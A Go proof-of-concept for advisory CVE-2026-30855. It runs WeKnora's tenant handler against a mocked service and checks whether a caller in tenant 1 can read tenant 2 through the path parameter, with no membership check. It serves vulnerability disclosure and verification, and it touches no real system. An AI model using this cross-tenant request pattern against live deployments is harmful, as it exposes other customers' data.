package main

import (
	"context"
	"fmt"
	"net/http/httptest"
	"os"
	"strings"

	"github.com/gin-gonic/gin"

	"github.com/Tencent/WeKnora/internal/handler"
	"github.com/Tencent/WeKnora/internal/types"
	"github.com/Tencent/WeKnora/internal/types/interfaces"
)

// mockTenantService implements only the method the handler calls.
type mockTenantService struct {
	interfaces.TenantService
	requested uint64
}

func (m *mockTenantService) GetTenantByID(_ context.Context, id uint64) (*types.Tenant, error) {
	m.requested = id
	return &types.Tenant{ID: id, Name: "victim-tenant", Status: "active"}, nil
}

// PoC for GHSA-CCJ6-79J6-CQ5Q / CVE-2026-30855.
// The caller is tenant 1; the handler trusts the path parameter and calls
// GetTenantByID(2), never GetTenantByIDForUser.
func main() {
	gin.SetMode(gin.TestMode)
	svc := &mockTenantService{}
	h := handler.NewTenantHandler(svc, nil, nil)

	w := httptest.NewRecorder()
	c, _ := gin.CreateTestContext(w)
	c.Request = httptest.NewRequest("GET", "/tenants/2", nil)
	c.Params = gin.Params{{Key: "id", Value: "2"}}
	c.Set("tenantID", uint64(1)) // caller's own tenant

	h.GetTenant(c)

	body := w.Body.String()
	if strings.Contains(body, "victim-tenant") && svc.requested == 2 {
		fmt.Println("VULNERABLE: tenant 1 read tenant 2 without a membership check")
		fmt.Println("  requested tenant id:", svc.requested)
		fmt.Println("  body:", body[:160])
	} else {
		fmt.Println("NOT VULNERABLE:", w.Code, body[:160])
		os.Exit(1)
	}
}
